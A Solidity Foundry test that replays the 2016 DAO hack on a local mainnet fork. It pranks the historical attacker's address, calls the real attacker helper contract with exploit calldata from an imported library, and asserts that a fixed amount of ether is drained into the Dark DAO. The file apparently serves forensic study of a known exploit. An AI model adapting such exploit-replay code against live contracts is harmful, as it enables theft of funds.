// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {console2} from "forge-std/console2.sol";
import {Test} from "forge-std/Test.sol";
import {HistoricalDaoAttackHelperReadable} from "../src/HistoricalDaoAttackHelperReadable.sol";

interface ITheDAO {
    function balanceOf(address account) external view returns (uint256);
}

contract TheDaoHackTest is Test {
    address payable internal constant THE_DAO = payable(0xBB9bc244D798123fDe783fCc1C72d3Bb8C189413);
    address internal constant ATTACKER_HELPER = 0xC0ee9dB1a9E07cA63E4fF0d5FB6F86Bf68D47b89;
    address internal constant ATTACKER_HELPER_TWIN = 0xF835A0247b0063C04EF22006eBe57c5F11977Cc4;
    address internal constant ATTACKER_OWNER = 0x969837498944aE1dC0DCAc2D0c65634c88729b2D;
    address internal constant ATTACKER_PAYOUT_RECEIVER = 0xF35e2cC8E6523d683eD44870f5B7cC785051a77D;
    address payable internal constant THE_DARK_DAO = payable(0x304a554a310C7e546dfe434669C62820b7D83490);

    bytes32 internal constant ATTACK_TX_HASH = 0x0ec3f2488a93839524add10ea229e773f6bc891b4eb4794c3337d4495263790b;

    uint256 internal constant DEFAULT_PRE_ATTACK_BLOCK = 1_718_494;
    uint256 internal constant EXPLOIT_BLOCK = 1_718_497;
    uint256 internal constant EXPECTED_DRAIN_WEI = 2_322_509_082_843_435_582_024;

    uint256 internal preAttackBlock;

    function setUp() external {
        preAttackBlock = DEFAULT_PRE_ATTACK_BLOCK;
        vm.createSelectFork(vm.rpcUrl("mainnet"), preAttackBlock);

        vm.label(THE_DAO, "TheDAO");
        vm.label(ATTACKER_HELPER, "AttackerHelper");
        vm.label(ATTACKER_HELPER_TWIN, "AttackerHelperTwin");
        vm.label(ATTACKER_OWNER, "AttackerOwner");
        vm.label(ATTACKER_PAYOUT_RECEIVER, "AttackerPayoutReceiver");
        vm.label(THE_DARK_DAO, "TheDarkDAO");
    }

    function testFork_ExecuteTheDaoHack() external {
        assertEq(block.number, preAttackBlock);
        assertLt(preAttackBlock, EXPLOIT_BLOCK);

        uint256 daoBalanceThreeBlocksBefore = THE_DAO.balance;
        assertGt(daoBalanceThreeBlocksBefore, EXPECTED_DRAIN_WEI);
        assertEq(THE_DARK_DAO.code.length, 0);
        assertEq(THE_DARK_DAO.balance, 0);
        assertGt(ATTACKER_HELPER.code.length, 0);
        assertGt(ATTACKER_HELPER_TWIN.code.length, 0);
        assertGt(ITheDAO(THE_DAO).balanceOf(ATTACKER_HELPER), 0);

        // Move to the exploit block while replaying only the transactions mined before the attack tx.
        vm.rollFork(ATTACK_TX_HASH);

        assertEq(block.number, EXPLOIT_BLOCK);
        assertEq(THE_DARK_DAO.code.length, 0);
        assertEq(THE_DARK_DAO.balance, 0);

        uint256 daoBalanceRightBeforeAttack = THE_DAO.balance;
        uint256 payoutReceiverBalanceBefore = ATTACKER_PAYOUT_RECEIVER.balance;
        uint256 attackerTokenBalanceBefore = ITheDAO(THE_DAO).balanceOf(ATTACKER_HELPER);

        vm.deal(ATTACKER_OWNER, HistoricalDaoAttackHelperReadable.ATTACK_CALL_VALUE);

        // Execute the exploit through the real historical attacker helper contract,
        // not through a replayed tx hash.
        vm.prank(ATTACKER_OWNER);
        (bool success,) = ATTACKER_HELPER.call{value: HistoricalDaoAttackHelperReadable.ATTACK_CALL_VALUE}(
            HistoricalDaoAttackHelperReadable.exploitCalldata()
        );
        assertTrue(success);

        uint256 daoBalanceAfterAttack = THE_DAO.balance;
        uint256 darkDaoBalanceAfterAttack = THE_DARK_DAO.balance;
        uint256 drained = daoBalanceRightBeforeAttack - daoBalanceAfterAttack;
        uint256 payoutReceiverBalanceAfter = ATTACKER_PAYOUT_RECEIVER.balance;
        uint256 attackerTokenBalanceAfter = ITheDAO(THE_DAO).balanceOf(ATTACKER_HELPER);

        console2.log("DAO before attack (wei):", daoBalanceRightBeforeAttack);
        console2.log("Stolen funds (wei):", drained);
        console2.log("DAO after attack (wei):", daoBalanceAfterAttack);

        assertEq(block.number, EXPLOIT_BLOCK);
        assertGt(THE_DARK_DAO.code.length, 0);
        assertEq(drained, EXPECTED_DRAIN_WEI);
        assertEq(darkDaoBalanceAfterAttack, EXPECTED_DRAIN_WEI);
        assertLt(daoBalanceAfterAttack, daoBalanceRightBeforeAttack);
        assertGt(payoutReceiverBalanceAfter, payoutReceiverBalanceBefore);
        assertLt(attackerTokenBalanceAfter, attackerTokenBalanceBefore);
    }
}
